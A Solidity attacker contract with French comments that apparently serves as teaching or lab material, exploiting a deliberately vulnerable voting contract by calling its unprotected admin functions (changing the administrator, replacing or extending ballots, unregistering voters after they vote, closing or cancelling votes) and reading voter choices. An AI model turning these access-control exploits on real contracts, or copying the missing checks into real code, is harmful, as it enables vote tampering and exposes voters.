
// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "./DemosVote_vulnerable.sol";

contract DemosVote_Attaquant {
    DemosVote public cible;

    // Le contrat attaquant reçoit l'adresse du contrat vulnérable.
    constructor(address adresseCible) {
        cible = DemosVote(adresseCible);
    }

    // F1 : appeler une fonction administrative sans être administrateur.
    function attaquerInscription(address electeur) external {
        cible.inscrireElecteur(electeur);
    }

    function attaquerModificationAdmin(address nouvelAdmin) external {
        cible.modifierAdministrateur(nouvelAdmin);
    }

    // F2 : remplacer un scrutin existant.
    function attaquerRemplacementScrutin(
        string memory question,
        string[] memory options,
        uint dureeHeures
    ) external {
        cible.creerScrutin(question, options, dureeHeures);
    }

    // F3 : créer un scrutin avec des paramètres invalides.
    function attaquerCreationInvalide(
        string memory question,
        string[] memory options,
        uint dureeHeures
    ) external {
        cible.creerScrutin(question, options, dureeHeures);
    }

    // F4 : modifier la date de fin sans autorisation.
    function attaquerProlongation(uint nouvellesHeures) external {
        cible.prolongerVote(nouvellesHeures);
    }

    // F5 : consulter publiquement les données d'un électeur.
    function lireVote(address electeur)
        external
        view
        returns (bool inscrit, bool aVote, uint choix)
    {
        return cible.electeurs(electeur);
    }

    // F6 : désinscrire un électeur après son vote.
    function attaquerDesinscription(address electeur) external {
        cible.desinscrireElecteur(electeur);
    }

    // Autres actions administratives accessibles sans autorisation.
    function attaquerCloture() external {
        cible.cloturerScrutin();
    }

    function attaquerAnnulation() external {
        cible.annulerScrutin();
    }
}
